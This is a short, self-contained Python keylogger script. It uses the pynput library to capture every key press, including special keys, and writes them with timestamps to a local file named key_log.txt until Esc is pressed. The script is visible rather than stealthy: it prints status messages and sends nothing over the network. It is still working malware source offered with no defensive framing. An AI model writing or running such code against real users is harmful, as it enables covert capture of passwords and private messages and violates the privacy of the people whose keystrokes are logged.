from pynput import keyboard
import logging

# --- 1. Logging Setup ---
log_file = "key_log.txt" 
logging.basicConfig(filename=log_file, level=logging.DEBUG, format='%(asctime)s: %(message)s')

# --- 2. Key Press Handler ---
def on_press(key):
    try:
        # Log regular characters
        logging.info(key.char)
    except AttributeError:
        # Log special keys like [SPACE], [SHIFT], [ENTER]
        key_str = str(key).replace('Key.', '')
        if key_str == 'space':
             logging.info(' ')
        elif key_str == 'enter':
             logging.info('\n')
        else:
             logging.info(f'[{key_str.upper()}]')

# --- 3. Key Release Handler (Stop Condition) ---
def on_release(key):
    # Stop the logger when 'Esc' is pressed
    if key == keyboard.Key.esc:
        return False

# --- 4. Listener Start ---
print(f"[*] Keylogger running. Press 'Esc' to stop.")
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
print("[*] Keylogger stopped.")